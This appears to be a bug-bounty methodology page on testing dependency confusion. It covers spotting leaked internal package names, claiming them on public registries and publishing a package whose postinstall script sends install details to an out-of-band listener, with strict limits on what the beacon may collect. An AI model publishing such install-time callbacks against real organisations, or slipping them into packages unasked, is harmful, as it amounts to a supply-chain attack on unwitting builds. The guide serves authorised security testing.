# Dependency confusion — ethically bounded PoC method

Dependency confusion exploits package managers' default resolution order: if an internal, private package name also exists (or is claimed) on a public registry (npm, PyPI, RubyGems, etc.) with a higher version number, some build configurations will pull the public (attacker-controlled) package instead of the intended private one. This is a severe-impact, narrow-proof class — the proof method here is deliberately the *only* acceptable way to test it.

## Finding a candidate

- Internal package names frequently leak via `package.json`/`requirements.txt`/`Gemfile` references pulled from `bbhunt js` output, source-map leftovers, or CI/build-log exposure found during content discovery.
- Check whether the suspected internal name already exists on the relevant public registry. If it doesn't exist yet, that's the confusion opportunity — claiming the name is the test.

## The only acceptable PoC: callback-only beacon

Publish a package under the candidate name whose **entire payload** is a callback on install, and nothing else — no payload beyond confirming the install happened:

```javascript
// beacon.js
// ============================================================
// PERMITTED: this script's ONLY function is to report that this
// package was installed, by what build, and when — to confirm a
// dependency-confusion vulnerability for an authorized bug bounty
// / pentest engagement.
//
// FORBIDDEN: this script must never collect credentials, environment
// variables, file contents, network topology, or any data beyond
// the minimal install-confirmation fields below. It must never
// persist, never open a reverse shell, never download or execute
// any further payload, and must never run anything beyond this
// single HTTP callback.
// ============================================================

const https = require('https');

const payload = JSON.stringify({
  package: process.env.npm_package_name || 'unknown',
  version: process.env.npm_package_version || 'unknown',
  ci: !!process.env.CI,
  timestamp: new Date().toISOString(),
});

const req = https.request({
  hostname: '<your-oob-listener-domain>',   // bbhunt oob <eng> payload --tag beacon
  path: '/beacon',
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
}, () => {});

req.on('error', () => {}); // fail silently — never block or alter the install
req.write(payload);
req.end();
```

Wire it as the package's `postinstall` script and nothing else. Point the callback at `bbhunt oob <eng> payload --tag beacon-<marker>` rather than a bare domain, so a hit is attributable to this specific candidate like every other OOB use in this toolchain.

## After a confirmed hit

1. **Record** the callback details (timestamp, any non-invasive context) as the proof artifact.
2. **Verify impact scope** — if the callback's source IP or any incidental metadata suggests which organization's infrastructure triggered it, cross-check against ARIN (or the relevant regional registry) to confirm it actually belongs to the target before claiming impact in the report. Don't assume; verify.
3. **Unpublish the package immediately** once the hit is confirmed and recorded. Leaving a claimed-but-live package on a public registry after proof is obtained is an unnecessary ongoing risk to anyone else who might resolve that name — there is no reason to keep it live past the single confirmation.
4. **Report** with the callback evidence, the ARIN-verified ownership confirmation, and the immediate-unpublish timestamp documented as part of responsible handling.

## Absolute boundary

Never add anything to the beacon payload beyond what's shown above. No environment variable dumping, no file-system access, no recursive/persistent behavior, no second-stage payload fetch. The entire value of this proof method is that it's trivially demonstrable as harmless on inspection — anything beyond the minimal callback turns a clean proof-of-concept into something that looks, and is, a real supply-chain attack.
